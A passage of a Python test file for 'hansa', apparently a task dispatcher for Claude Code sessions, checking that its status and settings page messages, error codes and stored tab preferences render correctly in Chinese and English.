        for state, error, zh in cases:
            with self.subTest(state=state):
                self.desk.change(tid, lambda m: {"state":state, "error":error})
                if state == "queued":
                    run.hold(self.desk, tid, "a", error, "", "worker")
                # The same payload the task endpoint serves, without needing a port.
                task = views.task_page(self.desk, tid) if hasattr(views, "task_page") else {
                    "meta":self.desk.meta(tid), "text":views.show_text(self.desk, tid, full=True)}
                page = self.message_page(views.status(self.desk), task=task)
                self.assertIn(zh, page["status"])
                self.assertIn(zh, page["task"])
                self.assertNotIn(error, page["task"])
                self.assertIn(error, views.show_text(self.desk, tid, full=True))
                if state == "queued":
                    self.assertIn("bwrap: permission denied <&>", page["task"])

    def test_page_exception_warning_is_chinese_only(self):
        from hansa.desk import public_settings
        settings = public_settings(self.desk)
        settings["settings"].update(release_forbidden=["kept"], release_forbidden_except=[{"entry":"gone", "lanes":["a"]}])
        page = self.message_page(settings=settings)
        self.assertIn("第 1 条豁免（工作线 a）", page["settings"])
        self.assertIn("此禁词不在禁词列表上", page["settings"])
        self.assertNotIn("exception 1", page["settings"])
        self.assertNotIn("names no entry", page["settings"])
        self.assertIn("names no entry", self.message_page(settings=settings, language="en")["settings"])
        settings["settings"]["release_forbidden_except"][0]["lanes"] = ["missing-lane"]
        page = self.message_page(settings=settings)
        self.assertIn("missing-lane", page["settings"])
        self.assertIn("此工作线不在工作台上", page["settings"])
        self.assertNotIn("此 lane", page["settings"])

    def test_page_message_variants_and_original_values(self):
        from hansa import page_messages as pm, plugin, run
        samples = [
            (plugin.version_problem("2.1.1"), "请升级"),
            ("its copy would be in a folder another account could change: /example/mod <&>", "/example/mod <&>"),
            (plugin.failed({}, "copying the mod into /example/mod <&>", OSError("read only"))["why"], "复制"),
            (plugin.failed({}, "making the mod's folder /example/mod <&>", OSError("read only"))["why"], "创建"),
            (plugin.failed({}, "finding the folder for the mod's copy (the home folder)", KeyError("home"))["why"], "主目录"),
            (plugin.failed({}, "asking Claude Code its version (claude --version)", OSError("bad executable"))["why"], "读取版本"),
            ("hansa serve started 2026-11-10 12:00, before new was installed 2026-11-11 12:00: restart it", "重启"),
            ("srt CANNOT RUN (as hansa serve saw it, 11-10 12:00): it is at /example/srt <&>, but a sandboxed `true` failed: bwrap: denied. Setups and checks do not run until this is fixed (hansa explain server)", "bwrap: denied"),
            ("alert command FAILED 2026-11-10 12:00 (timed out after 30 s) · the principal's, on the page", "30 秒后超时"),
            ("alert command FAILED 2026-11-10 12:00 (exit 4): its output was not kept, as the alert held a one-time code · the principal's, on the page", "一次性码"),
            ("the coordinator's session demo cannot be reached: its inbox /example/inbox is gone (no such file) for 9 min, as after a restart of the session in place (Claude Code's /restart gives it a new inbox); hansa keeps the lines · next: hansa notify on, from that session", "收件箱 /example/inbox"),
            ("the coordinator's session demo cannot be reached: its inbox refuses posts for 9 min; hansa keeps the lines and tries again", "拒收 9 分钟"),
            ("the coordinator's session demo has waited on its window for 9 min (a permission dialog or a question), with what hansa posted to it unanswered", "权限对话框"),
            ("waiting for review while the coordinator's session demo is idle: t0001 for 9 min, t0002 for 3 min", "t0002 已等 3 分钟"),
            ("not in settings", "设置中没有"), ("no endpoint address", "没有接口地址"), ("no key", "没有密钥"),
            ("credit balance too low", "余额不足"), ("no answer", "没有收到答复"),
            ("not logged in (Please run /login)", "尚未登录"),
            ("cancelled", "已取消"), ("cancelled before it started", "开始前"),
            ("out of quota (HTTP 429): service <&>", "用量已达上限"),
            ("key rejected (HTTP 401): service <&>", "密钥被拒绝"),
            ("opus: answered, but stopped at the turn limit", "opus：已答复"),
            ("the provider was overloaded (HTTP 529)", "服务商过载"),
            ("the provider had a server error (HTTP 502)", "服务器错误"),
            ("the connection to the provider failed (ECONNRESET)", "连接服务商失败"),
            ("could not start: [Errno 2] No such file or directory: '/example/note <&>'", "/example/note <&>"),
            ("could not start: the lane's setup could not run: bwrap: denied", "准备命令无法运行"),
            ("its repository folder /example/repo <&> is gone (moved or removed)", "仓库文件夹"),
            ("git cannot prepare its worktree /example/tree <&>: fatal: not a repository", "工作树"),
            ("the lane's setup command failed (exit 4), so the worker never started; hansa show t0001 has the setup's last lines", "退出码 4"),
            (f"stopped at the ceiling of 30 minutes: {run.CEILING}", "30 分钟"),
            (f"stopped at the ceiling of 12 turns: {run.CEILING}", "12 轮"),
            (f"stopped at the ceiling of 45 minutes; its report was written after the stop: {run.CEILING}", "补写"),
            (f"stopped at the ceiling of 45 minutes, and its report was not written in the 10 minutes given after the "
             f"stop either: {run.CEILING}", "10 分钟内也没有"),
            (f"stopped at the ceiling of 200 turns; its report was written after the stop: {run.CEILING}", "轮次上限（200 轮）"),
            (f"stopped at the ceiling of 200 turns, and its report was not written in the 10 minutes given after the "
             f"stop either: {run.CEILING}", "轮次上限（200 轮）"),
            ("error: no output (exit 1)", "没有输出"),
            ("error: model said <&>", "程序报告"),
            ("hansa serve stopped as it started the release, so whether its command ran is not known: read its output (hansa release), and ask again if it has to go out", "hansa up"),
        ]
        records = [pm.describe(raw) for raw, zh in samples]
        for language in ("zh", "en"):
            shown = self.message_page(samples=records, language=language)["samples"]
            for (raw, zh), record, text in zip(samples, records, shown):
                with self.subTest(raw=raw, language=language):
                    self.assertNotEqual(record["code"], "unknown")
                    self.assertIn(zh, text) if language == "zh" else self.assertEqual(raw, text)
                    self.assertNotIn("undefined", text)

    def test_page_messages_are_tied_to_the_sentences_hansa_writes(self):
        """Every exact sentence, prefix and pattern of page_messages, as the code that writes it writes it: a
        rewording there fails here, rather than the Chinese page falling back to English unnoticed."""
        from hansa import page_messages as pm, plugin, run, run_sandbox, release, alert, notify, desk as desk_module
        records = []

        def tie(text, code, **values):
            records.append(self.assert_page_code(text, code, **values))

        # the claude hansa runs, and the mod's preparation (plugin.plan), each step failing in turn
        with unittest.mock.patch.object(desk_module, "program_candidates", return_value=[]):
            with self.assertRaises(RuntimeError) as raised:
                desk_module.claude_bin({"PATH": ""})
        tie(str(raised.exception), "claude_missing")
        new, mod_dir = ".".join(str(x + 1) for x in plugin.MOD_NEEDS), self.tmp / "mod <&>"

        def plan(**patches):
            with contextlib.ExitStack() as stack:
                for name, how in patches.items():
                    stack.enter_context(unittest.mock.patch.object(plugin, name, **how))
                return plugin.plan(self.desk, str(self.tmp / "claude"))["why"]
        tie(plan(version={"side_effect": OSError("bad executable")}), "mod_version", said="OSError: bad executable")
        tie(plan(version={"return_value": ""}), "mod_version_unknown")
        tie(plan(version={"return_value": "0.0.1"}), "mod_old", version="0.0.1",
            needs=".".join(map(str, plugin.NEEDS)))
        tie(plan(version={"return_value": new}, home={"side_effect": KeyError("home")}), "mod_home",
            said="KeyError: 'home'")
        tie(plan(version={"return_value": new}, home={"return_value": mod_dir},
                 mkdir_private={"side_effect": OSError("read only")}), "mod_mkdir", path=str(mod_dir),
            said="OSError: read only")
        tie(plan(version={"return_value": new}, home={"return_value": mod_dir}, mkdir_private={},
                 folder_problem={"return_value": f"{mod_dir} is writable by others"}), "mod_folder",
            path=f"{mod_dir} is writable by others")
        tie(plan(version={"return_value": new}, home={"return_value": mod_dir}, mkdir_private={},
                 folder_problem={"return_value": ""}, copy={"side_effect": OSError("disk full")}), "mod_copy",
            path=str(mod_dir), said="OSError: disk full")

        # a provider's problem (provider_problem), its run's ending (unusable_reason, network_reason, model_text)
        s = self.desk.settings()
        tie(run.provider_problem(self.desk, s, "nowhere"), "missing_provider")
        s["providers"]["mimo"] = {"kind": "compatible", "model": "mimo-x", "effort": ""}
        tie(run.provider_problem(self.desk, s, "mimo"), "no_endpoint")
        s["providers"]["mimo"]["base_url"] = "https://example.invalid"
        tie(run.provider_problem(self.desk, s, "mimo"), "no_key")
        tie(run.unusable_reason({"is_error": True, "api_error_status": 402}, "")[1], "credit_low")
        tie(run.unusable_reason({"is_error": True, "result": "Not logged in · Please run /login"}, "")[1],
            "not_logged_in")
        tie(run.unusable_reason({"is_error": True, "api_error_status": 429}, "")[1], "provider_quota",
            said="HTTP 429", detail=None)
        tie(run.unusable_reason({"is_error": True, "api_error_status": 401}, "")[1], "provider_key",
            said="HTTP 401", detail=None)
        records.append(self.assert_page_code(
            run.unusable_reason({"is_error": True, "api_error_status": 401}, "", codex=True)[1], "codex_not_logged_in",
            codex=True, status="401"))
        # what keeps an Antigravity provider from running here (run.antigravity_problem)
        ag = {"antigravity_path": str(self.tmp / "no agy <&>"), "antigravity_home": str(self.tmp)}
        adapter = self.tmp / "ag" / "bin" / "claude-or-agy"
        adapter.parent.mkdir(parents=True)
        adapter.write_text("#!/bin/sh\n")
        adapter.chmod(0o755)
        with unittest.mock.patch.object(run.sys, "platform", "linux"):
            tie(run.antigravity_problem(ag), "antigravity_not_mac")
        with unittest.mock.patch.object(run.sys, "platform", "darwin"), \
                unittest.mock.patch("hansa.run_providers.ANTIGRAVITY_ADAPTER", adapter):
            tie(run.antigravity_problem(ag), "antigravity_cannot_run", what="program", path=ag["antigravity_path"])
            tie(run.antigravity_problem({**ag, "antigravity_path": str(adapter)}), "antigravity_missing",
                path=str(self.tmp / "ag" / "shim" / "hansa_antigravity_shim.py"))
        tie(run.network_reason({"is_error": True, "api_error_status": 529}, ""), "provider_overloaded", said="HTTP 529")
        tie(run.network_reason({"is_error": True, "api_error_status": 502}, ""), "provider_server", said="HTTP 502")
        tie(run.network_reason({"is_error": True, "result": "API Error: ECONNRESET"}, ""), "provider_network",
            said="ECONNRESET")
        tie(run.model_text("gone-model <&>"), "provider_model", model="gone-model <&>")
        tie(run.model_text("gone-model <&>", kind="codex"), "provider_model", model="gone-model <&>", kind="codex")
        tie(run.model_text("gone-model <&>", kind="subscription"), "provider_model", model="gone-model <&>",
            kind="subscription")

        # a provider check (check_provider) of each ending, with the program's answer given
        self.assertEqual(self.desk.save_settings(s), [])
        self.desk.write_key("mimo", "sk-test-ping-0001")

        def check(answer=None, **how):
            with unittest.mock.patch.object(run.subprocess, "run", **how) if how else \
                    unittest.mock.patch.object(run.subprocess, "run", lambda argv, **kw: subprocess.CompletedProcess(
                        argv, 1, json.dumps(answer) if answer else "", "")):
                return run.check_provider(self.desk, "mimo")["detail"]
        tie(check(), "no_answer")
        tie(check(side_effect=subprocess.TimeoutExpired("claude", 90)), "provider_timeout", seconds="90")
        tie(check({"subtype": "error_max_turns", "stop_reason": "tool_use", "terminal_reason": "max_turns",
                   "modelUsage": {"mimo-x": {}}}), "provider_turn_limit", models="mimo-x")
        tie(check({"is_error": True, "api_error_status": 429, "result": '{"message": "slow down <&>"}'}),
            "provider_quota", said="HTTP 429", detail="slow down <&>")
        tie(check({"is_error": True, "api_error_status": 401, "result": '{"message": "bad key <&>"}'}),
            "provider_key", said="HTTP 401", detail="bad key <&>")

        # a task's start: cancelled meanwhile, or not started (not_started), the lane's repository or worktree
        tid = self.desk.new_task("Add hello.txt")
        self.desk.update(tid, cancel=True)
        self.assertTrue(run.cancelled_before_start(self.desk, tid))
        tie(self.desk.meta(tid)["error"], "cancelled_before_start")
        tid = self.desk.new_task("Add hello.txt")
        run.not_started(self.desk, tid, FileNotFoundError(2, "No such file or directory", "/example/tool <&>"))
        tie(self.desk.meta(tid)["error"], "task_start", reason="unknown")
        tid = self.desk.new_task("Add hello.txt")
        run.not_started(self.desk, tid, run.SrtCannotRun("bwrap: denied"))
        tie(self.desk.meta(tid)["error"], "task_start", reason="setup_start")
        tie(str(run.SandboxRefused("sandbox_apply: Invalid argument")), "sandbox_start", reason="unknown")
        tid, gone = self.desk.new_task("Add hello.txt"), self.tmp / "gone <&>"
        moved = self.desk.settings()
        moved["lanes"]["a"]["repo"] = str(gone)
        with unittest.mock.patch.object(self.desk, "settings", return_value=moved), \
                self.assertRaises(run.LaneCannotStart) as raised:
            run.start(self.desk, tid, "a", "claude")
        tie(str(raised.exception), "repository_missing", path=str(gone))
        tree = self.tmp / "tree <&>"
        tree.mkdir()
        (tree / ".git").write_text("gitdir: /example\n")
        with unittest.mock.patch("hansa.run_worktrees.check_git_file"), \
                unittest.mock.patch("hansa.run_worktrees.clear_repos_inside", side_effect=RuntimeError("fatal: not a repository")), \
                self.assertRaises(run.LaneCannotStart) as raised:
            run.ready_worktree(self.desk, self.repo, tree, tid, "HEAD")
        tie(str(raised.exception), "worktree_failed", path=str(tree), said="fatal: not a repository")

        # the server's warnings: its code (serve_code), srt (srt_problem), the alert command (failure_line)
        server = {"state": "running", "pid": 4242}
        write_json(self.desk.state_dir / "serve-code", {"pid": 4242, "build": "old-build", "installed": 1700000000})
        with unittest.mock.patch.object(run, "build", return_value="new-build"), \
                unittest.mock.patch.object(run, "installed", return_value=1800000000):
            tie(run.serve_code(self.desk, server), "serve_code", build="new-build",
                installed=run.installed_text(1800000000).removeprefix("installed "))
            (self.desk.state_dir / "serve-code").unlink()
            lock = self.desk.state_dir / "serve.lock"
            if not lock.exists():
                lock.write_text("")
            os.utime(lock, (1700000000, 1700000000))
            tie(run.serve_code(self.desk, server), "serve_started", build="new-build")
        lanes = self.desk.settings()
        lanes["lanes"]["a"]["setup"] = "true"
        with unittest.mock.patch.object(run_sandbox, "srt_record", return_value={}), \
                unittest.mock.patch.object(run.shutil, "which", return_value=None):
            tie(run.srt_problem(self.desk, lanes), "srt_missing")
        with unittest.mock.patch.object(run_sandbox, "srt_record", return_value={"at": 1700000000, "found": False}):
            tie(run.srt_problem(self.desk, lanes), "srt_missing")
        with unittest.mock.patch.object(run_sandbox, "srt_record", return_value={
                "at": 1700000000, "found": True, "path": "/example/srt <&>", "said": "bwrap: denied"}):
            tie(run.srt_problem(self.desk, lanes), "srt_failed", path="/example/srt <&>", said="bwrap: denied")
        for failed, values in (({"exit": 4, "tail": ["program <&>"]}, dict(timeout=False, number="4", said="program <&>")),
                               ({"timed_out": True, "limit": 30}, dict(timeout=True, number="30", said=None)),
                               ({"exit": 4, "withheld": True}, dict(withheld=True, number="4"))):
            with unittest.mock.patch.object(alert, "_last", return_value={"failed": {"at": 1700000000, **failed}}):
                tie(alert.failure_line(self.desk), "alert_failed", **values)

        # the coordinator's session (coordinator_lines, turn_line), as hansa status says it
        t = time.time()
        held = {"inbox": t - 600, "window": t - 600, "review": {"t0001": t - 540, "t0002": t - 180}}
        lives = [{"session": {"pid": 4242}, "name": "desk-4242", "coordinator": held},
                 {"session": {"pid": 4343}, "name": "", "socket": "/example/inbox <&>",
                  "last_post": {"gone": True, "since": t - 540}}]
        waits = {"task t0001": {"at": t - 3600, "line": "t0001 done"}}
        with unittest.mock.patch.object(notify, "live_records", return_value=lives):
            lines = alert.coordinator_lines(self.desk, self.desk.settings(), t)
        with unittest.mock.patch.object(notify, "live_records", return_value=[]), \
                unittest.mock.patch.object(alert, "_unheard", return_value={"waits": waits}), \
                unittest.mock.patch.object(alert, "_still", side_effect=lambda desk, w: w), \
                unittest.mock.patch.object(alert, "_line_now", return_value="task t0001 <&>"):
            lines += alert.coordinator_lines(self.desk, self.desk.settings(), t)
        codes = {}
        for line in lines:
            codes[pm.describe(line)["code"]] = line
        for code, values in (("coordinator_inbox", dict(who=notify.who(4242, "desk-4242"), minutes="10")),
                             ("coordinator_window", dict(who=notify.who(4242, "desk-4242"), minutes="10")),
                             ("coordinator_review", dict(tasks=[{"task": "t0001", "minutes": "9"},
                                                                {"task": "t0002", "minutes": "3"}])),
                             ("coordinator_inbox_gone", dict(path="/example/inbox <&>", minutes="9")),
                             ("coordinator_absent", dict(count="1", minutes="60", oldest="task t0001 <&>"))):
            with self.subTest(code=code):
                self.assertIn(code, codes, lines)
                tie(codes[code], code, **values)
        for principal in (False, True):
            line = alert.turn_line({"since": t - 600, "at": t - 600, "error": "authentication_failed", "reposts": 2,
                                    "principal": principal}, "demo", t, True)
            tie(line, "coordinator_principal" if principal else "coordinator_turn", who="demo",
                error="authentication_failed", **({} if principal else {"reposts": "2", "minutes": "10"}))

        # a release's ending (release.finish), its start (_not_started), and its run lost to a stopped server (_recover)
        self.with_release("true")
        self.commit_in_repo("release.txt", "release\n")
        self.hansa("release", "a")

        def ended(fields, end=lambda r: release.finish(self.desk, 1)):
            release.change(self.desk, 1, lambda r: {"problem": "", "timed_out": False, "lost": "", **fields})
            end(release.get(self.desk, 1))
            return release.get(self.desk, 1)["problem"]
        tie(ended({"state": "approved"}, lambda r: release._not_started(
            self.desk, r, FileNotFoundError(2, "No such file or directory", "/example/tool <&>"))),
            "release_start", reason="unknown")
        limit, whose = release.minutes(self.desk.settings(), release.get(self.desk, 1))
        tie(ended({"state": "running", "timed_out": True, "limit_min": limit, "limit_of": whose}), "release_limit",
            minutes=str(limit), target=None)
        targets = self.desk.settings()
        targets["lanes"]["a"]["targets"]["default"]["timeout_min"] = 12
        limit, whose = release.minutes(targets, release.get(self.desk, 1))
        tie(ended({"state": "running", "timed_out": True, "limit_min": limit, "limit_of": whose}), "release_limit",
            minutes="12", target="default")
        tie(ended({"state": "running"}), "release_interrupted")
        with unittest.mock.patch.object(release, "pids_with_arg", return_value=[]), \
                unittest.mock.patch.object(release, "leader", return_value=None):
            tie(ended({"state": "starting", "launch": "hansa-release-1"}, lambda r: release._recover(self.desk, r)),
                "release_lost")

        # every sentence, prefix and pattern of page_messages was met, here or in the run named for it
        wanted = set(pm.EXACT.values()) | set(pm.PREFIXES.values()) | {code for code, _ in pm.PATTERNS}
        met = {r["code"] for r in records} | {r["values"]["reason"]["code"] for r in records if "reason" in r["values"]}
        self.assertEqual(wanted - met, set(self.PAGE_CODES_TIED_IN_RUNS))
        # DeskTest and each subject's class split out of it (tests/test_hansa.py imports them at its end; imported here,
        # as an import at the top of this module would be a cycle), each name in one of them
        import tests.test_hansa  # noqa: F401
        classes = DeskCase.__subclasses__()
        for code, test in self.PAGE_CODES_TIED_IN_RUNS.items():
            with self.subTest(code=code, test=test):
                found = [c for c in classes if test in vars(c)]
                self.assertEqual(len(found), 1, f"{test} is a test of {[c.__name__ for c in found]}")
                source = inspect.getsource(getattr(found[0], test))
                self.assertIn("assert_page_code(", source)
                self.assertIn(f'"{code}"', source)
        # and the page words each in Chinese, and keeps hansa's sentence in English
        for language in ("zh", "en"):
            for record, text in zip(records, self.message_page(samples=records, language=language)["samples"]):
                with self.subTest(code=record["code"], language=language):
                    if language == "en":
                        self.assertEqual(text, record["text"])
                    else:
                        self.assertNotEqual(text, record["text"])
                        self.assertNotIn("undefined", text)
                        self.assertNotIn("null", text)
                        if record["code"].startswith("release_"):  # as the alerts word them (release_problem_zh)
                            self.assertEqual(text, pm.release_problem_zh(record["text"]))

    def test_page_words_a_run_that_ended_on_an_error(self):
        """run.finish's sentences for a run that ended on an error (its subtype, then the program's last line or no
        output), as the page words them: English as written, Chinese where the form is known."""
        from hansa import page_messages as pm
        line = "Traceback (most recent call last): ValueError: x <&>"
        rows = [("error: no output (exit 3)", "program_error", "没有输出（退出码 3）"),
                ("error: no output (exit None)", "program_error", "没有输出（没有退出码）"),
                ("error_during_execution: no output (exit 1)", "program_error", "没有输出（退出码 1）"),
                (f"error_during_execution: {line}", "program_error", line),
                ("error_something_new: x <&>", "unknown", None)]
        records = [pm.describe(text) for text, _, _ in rows]
        self.assertEqual([r["code"] for r in records], [code for _, code, _ in rows])
        en = self.message_page(samples=records, language="en")["samples"]
        zh = self.message_page(samples=records, language="zh")["samples"]
        for (text, code, words), english, chinese in zip(rows, en, zh):
            with self.subTest(text=text):
                self.assertEqual(english, text)
                if words is None:  # an unknown subtype stays in English, as any unknown sentence does
                    self.assertEqual(chinese, text)
                    continue
                self.assertIn(words, chinese)
                for english_word in ("error", "no output", "exit", "None"):
                    self.assertNotIn(english_word, chinese.replace(line, ""))

    def test_page_task_reason_does_not_translate_user_text(self):
        raw = "could not start: claude was not found; install Claude Code or set HANSA_CLAUDE"
        tid = self.desk.new_task("Keep this literal:\nerror: " + raw, lane="a")
        self.desk.change(tid, lambda m: {"state":"failed", "error":raw + "\nprogram <&>",
                                      "attempts":[{"provider":"claude", "at":time.time(), "error":"no answer in 25s", "kind":"credit"}]})
        page = self.message_page(task=views.task_page(self.desk, tid))
        self.assertIn("error: " + raw, page["task"])
        self.assertIn("原因：", page["task"])
        self.assertIn("program <&>", page["task"])
        self.assertIn("先前由 claude 运行", page["task"])
        self.assertIn("25 秒", page["task"])

    def test_page_unknown_message_keeps_english(self):
        st = views.status(self.desk)
        st.update(serve_code="future server warning <&>", serve_code_message={"code":"future", "values":{}, "text":"future server warning <&>"})
        for language in ("en", "zh"):
            self.assertIn("future server warning <&>", self.message_page(st, language=language)["warnings"])

    def test_page_at_work_lane_try(self):
        st = self.picture_status()
        st["lanes"][0]["trying"] = True
        st["at_work"] = [self.work_fixture("try")]
        for language, [page] in self.picture_pages(st):
            self.assert_work_row(page, language, "try", ("a", "Lane try" if language == "en" else "工作线试跑"))
            self.assertIn("trying" if language == "en" else "试跑中", page["rows"][0]["text"])
            self.assertNotIn("#", page["work"][0]["text"])

    def test_page_at_work_follows_tasks_without_changing_pipeline_or_lanes(self):
        st = self.picture_status()
        st["running"] = [self.picture_worker()]
        st["queued"] = [{"id": "next", "lane": "a", "title": "Next", "waiting": "busy"}]
        st["review"] = [{"id": "review", "lane": "b", "title": "Review", "check": True}]
        st["merging"] = [{"id": "merge", "lane": "m", "title": "Merge", "phase": "running", "minutes": 5, "limit_min": 20}]
        st["lanes"].append({**st["lanes"][0], "name": "m"})
        clock = "2026-11-13T08:00:00Z"
        before = dict(self.picture_pages(st, clock=clock))
        st["at_work"] = [self.work_fixture(kind) for kind in ("release", "watch", "try")]
        for language, [page] in self.picture_pages(st, clock=clock):
            self.assertEqual(page["progressOrder"], ["task:a", "task:m", "release", "watch", "try"])
            for field in ("rows", "boxes", "lists", "laneCount"):
                self.assertEqual(page[field], before[language][0][field])

    def test_page_at_work_phone_names_have_titles_and_wrap(self):
        st = self.picture_status()
        lane, target = "lane-" + "long" * 50 + "<&>", "target-" + "long" * 50 + "<&>"
        st["at_work"] = [self.work_fixture(kind, lane=lane, target=target if kind != "try" else None)
                         for kind in ("release", "watch", "try")]
        for language, [page] in self.picture_pages(st, "status-picture-mobile"):
            self.assertEqual(len(page["work"]), 3)
            for row in page["work"]:
                self.assertIn({"text":lane, "title":lane}, row["names"])
                if row["kind"] != "try":
                    self.assertIn({"text":target, "title":target}, row["names"])
            # The harness has no layout engine; the bench measures the rendered page at 390 px too.
            for selector, rules in ((".work-row", ("display:flex", "flex-wrap:wrap")),
                                    (".work-info", ("min-width:0", "overflow-wrap:anywhere"))):
                css = re.search(re.escape(selector) + r"\s*\{([^}]+)\}", page["css"])
                self.assertIsNotNone(css)
                for rule in rules:
                    self.assertIn(rule, css[1])

    def test_settings_dispatch_initial_state_in_both_languages(self):
        for language in ("en", "zh"):
            for paused in ("", "Review queue <&>"):
                with self.subTest(language=language, paused=paused):
                    page = self.relocated_panels_page("settings-dispatch-state", language, paused)
                    self.assertEqual(page["headings"][:3], ["Lanes", "Dispatch control", "General"] if language == "en"
                                     else ["工作线", "派发任务控制", "总体"])
                    self.assertFalse(page["hidden"])
                    self.assertEqual(page["nav"], page["headings"][0])
                    self.assertIn(("paused" if paused else "dispatching") if language == "en" else ("已暂停" if paused else "正在派发任务"), page["text"])
                    self.assertEqual(page["buttons"], [("Resume" if paused else "Pause") if language == "en" else ("恢复派发任务" if paused else "暂停派发任务")])
                    self.assertEqual(page["reasons"], [] if paused else ["reason (optional)" if language == "en" else "暂停原因（可不填）"])
                    if paused:
                        self.assertIn(paused, page["text"])

    def test_status_waiting_reason_codes_and_values_render_in_both_languages(self):
        from hansa import disk, memory, run
        import copy
        settings = self.desk.settings()
        base = run.waiting_looks(self.desk, settings, [], {"state": "up", "quiet": 0})
        st = self.picture_status()
        st["lanes"] = []
        expected = []

        def add(code, en, zh, *, lk=None, lanes=None, task=None, busy=None):
            s = copy.deepcopy(settings)
            if lanes is not None:
                s["lanes"] = lanes
            looks = {**base, **(lk or {})}
            m = {"lane": "a", **(task or {})}
            detail = run.waiting_detail(self.desk, s, m, busy or set(), looks)
            self.assertEqual(detail["waiting_code"], code)
            self.assertEqual(run.waiting_reason(self.desk, s, m, busy or set(), looks), detail["waiting"])
            st["queued"].append({"id": f"t{len(expected) + 1:04}", "title": "Queue", "lane": "a", **detail})
            expected.append((en, zh))
            return detail["waiting_values"]

        add("paused", "dispatch is paused", "派发任务已暂停", lk={"paused": "yes"})
        add("no_lanes", "no lanes in settings", "设置中没有工作线", lanes={}, task={"lane": None})
        add("no_work_lanes", "no lanes that take work", "没有接任务", lanes={"a": {"merge_lane": True}}, task={"lane": None})
        add("lanes", "lane b is not in settings", "设置中没有工作线 b", task={"lane": "b"})
        add("lanes", "takes no work", "不接任务", lanes={"a": {"merge_lane": True}})
        add("lanes", "takes only verifications", "只接核验", lanes={"a": {"verify_for": ["b"]}})
        add("lanes", "lane a is busy", "工作线 a 正忙", busy={"a"})
        add("lanes", "sandbox probe <&>", "沙箱暂缓", lk={"held": {"a": {"work": {"why": "sandbox probe <&>", "kind": "worker"}}}})
        for server, en, zh in (("up", "within seconds", "几秒内"), ("busy", "within seconds", "几秒内"),
                               ("gone", "not running", "后台未运行"), ("stuck", "6 min", "6 分钟")):
            values = add("ready", en, zh, lk={"server": {"state": server, "quiet": 360}, "not_looking": "busy" if server in ("gone", "stuck") else ""})
            self.assertEqual((values["lane"], values["provider"], values["seconds"]), ("a", "claude", 360))
        at = 1700000000
        problems = [("no endpoint address", {}, {}, "no endpoint address", "没有接口地址"),
                    ("no key", {}, {}, "no key", "没有密钥"),
                    ("not in settings", {}, {}, "not in settings", "没有这家服务商"),
                    ("credit rest", {"credit_since": at}, {}, "credit balance", "余额不足"),
                    ("quota rest", {"cool_until": time.time() + 3600, "rest_how": "fixed", "rest_minutes": 30}, {}, "30 minutes", "30 分钟"),
                    ("quota rest", {"cool_until": time.time() + 3600, "rest_how": "reset"}, {}, "reset time", "重置时间"),
                    ("login rest", {"cool_until": time.time() + 3600}, {}, "fix the login or key", "修复登录或密钥"),
                    ("network", {"unreachable_since": at, "unreachable_reason": "network <&>", "reason": "old rest"}, {}, "unreachable since", "无法连接"),
                    ("future provider problem <&>", {}, {}, "future provider problem <&>", "future provider problem <&>")]
        for problem, state, task, en, zh in problems:
            values = add("lanes", en, zh, lk={"problems": {"claude": problem}, "provider_state": {"claude": state}}, task=task)
            provider = values["reasons"][0]["values"]["providers"][0]
            self.assertEqual(provider["values"]["provider"], "claude")
            self.assertEqual(provider["text"], problem)
            if state.get("unreachable_since"):
                self.assertEqual(provider["values"]["why"], "network <&>")
        # Actual snapshots, including a volume with its own floor, supply structured resource values.
        vol = {"mount": "/small <&>", "free": disk.GB, "total": 8 * disk.GB, "what": ["desk"]}
        with unittest.mock.patch.object(disk, "held", return_value=[vol]):
            looks = run.waiting_looks(self.desk, settings, [], {"state": "up"})
            values = add("disk", "/small <&>", "磁盘空间", lk=looks)
            self.assertEqual(values["volumes"][0]["free"], "1.0 GB")
            self.assertEqual(values["volumes"][0]["floor"], "2 GB")
        with unittest.mock.patch.object(disk, "held", return_value=[]), \
                unittest.mock.patch.object(memory, "held", return_value=True), \
                unittest.mock.patch.object(memory, "record", return_value={"available": disk.GB, "total": 32 * disk.GB}):
            looks = run.waiting_looks(self.desk, settings, [], {"state": "up"})
            values = add("memory", "Available memory", "可用内存", lk=looks)
            self.assertEqual(values["available"], "1.0 GB")
        for language, [page] in self.picture_pages(st):
            with self.subTest(language=language):
                text = "".join(page["tables"])
                for en, zh in expected:
                    self.assertIn(en if language == "en" else zh, text)

    def test_page_keeps_settings_section_on_reload(self):
        output = self.page_preferences(actions=[{"tab": "settings"}, {"group": "security"}, {"reload": True}])
        self.assertEqual(output["snapshots"][-1]["group"], "security")
        self.assertEqual(output["snapshots"][-1]["tab"], "settings")
        self.assertEqual(output["snapshots"][-1]["session"], {"hansa.tab": "settings", "hansa.settingsSection": "security"})

    def test_page_keeps_status_on_reload(self):
        output = self.page_preferences(actions=[{"tab": "cost"}, {"tab": "status"}, {"reload": True}])
        self.assertEqual(output["snapshots"][-1]["tab"], "status")
        self.assertEqual(output["snapshots"][-1]["session"]["hansa.tab"], "status")

    def test_page_new_browser_tab_starts_on_status(self):
        output = self.page_preferences(local={"hansa.language": "zh-CN"},
                                       actions=[{"tab": "cost"}, {"period": 30}, {"newTab": True}])
        self.assertEqual(output["snapshots"][-1]["tab"], "status")
        self.assertEqual(output["snapshots"][-1]["language"], "zh-CN")
        self.assertNotIn("hansa.costPeriod", output["snapshots"][-1]["session"])

    def test_page_ignores_obsolete_tab_section_and_period(self):
        for value in ("old", "", "__proto__", "constructor", "toString", "0", "7.0", "NaN"):
            with self.subTest(value=value):
                output = self.page_preferences(session={"hansa.tab": value, "hansa.settingsSection": value,
                                                       "hansa.costPeriod": value},
                                               actions=[{"tab": "settings"}, {"tab": "cost"}])
                self.assertEqual(output["snapshots"][0]["tab"], "status")
                self.assertEqual(output["snapshots"][1]["group"], "providers")
                self.assertEqual(output["snapshots"][2]["period"], "7")

    def test_page_storage_missing_or_throwing_keeps_page_working(self):
        for name in ("sessionMode", "localMode"):
            for mode in ("missing", "access", "read", "write"):
                with self.subTest(storage=name, mode=mode):
                    output = self.page_preferences(language="zh-TW", **{name: mode},
                                                   actions=[{"tab": "settings"}, {"group": "prices"},
                                                            {"tab": "cost"}, {"period": 30}, {"reload": True}])
                    self.assertEqual(output["snapshots"][0]["tab"], "status")
                    self.assertEqual(output["snapshots"][0]["language"], "zh-CN")
                    self.assertEqual(output["snapshots"][-1]["tab"], "status" if name == "sessionMode" else "cost")
                    # A blocked language write must also leave the control usable without an exception.
                    output = self.page_preferences(**{name: mode}, actions=[{"language": "zh-CN"}])
                    self.assertEqual(output["reloads"], 1)
                    self.assertEqual(output["snapshots"][-1]["language"], "en" if name == "localMode" else "zh-CN")
